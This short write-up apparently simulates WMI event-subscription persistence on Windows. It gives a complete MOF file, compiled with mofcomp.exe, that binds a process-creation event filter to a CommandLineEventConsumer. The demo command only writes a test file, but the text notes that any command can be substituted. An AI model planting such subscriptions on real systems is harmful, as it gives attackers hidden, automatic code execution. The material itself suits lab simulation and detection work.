# WMI Subscription Event


## The Attack Simulation 

for this simulation I will be using Managed Object Format (MOF) and mofcomp.exe to compile it but there are so many other ways to do this as well.

MOF file content:

>#pragma namespace ("\\\\.\\root\\subscription")
instance of __EventFilter as $Filter
{
    Name = "Process Start Test Filter";
    EventNamespace = "root\\cimv2";
    Query = "SELECT * FROM __InstanceCreationEvent WITHIN 2 WHERE TargetInstance ISA \"Win32_Process\"";
    QueryLanguage = "WQL";
};
instance of CommandLineEventConsumer as $Consumer
{
    Name = "Process Start Test Consumer";
    CommandLineTemplate = "C:\\Windows\\System32\\cmd.exe /c echo testing the mof file>> C:\\Windows\\Temp\\ test.txt";
};
instance of __FilterToConsumerBinding
{
    Filter = $Filter;
    Consumer = $Consumer;
};

in this file you can put any conditions you want under __EventFilter and any command you want to run under CommandLineEventConsumer, but you do not have to use these conditions or even classes for this test I just went with this logic "when any windows process runs create the test.txt file in C\Windows\Temp dir containing testing the mof file".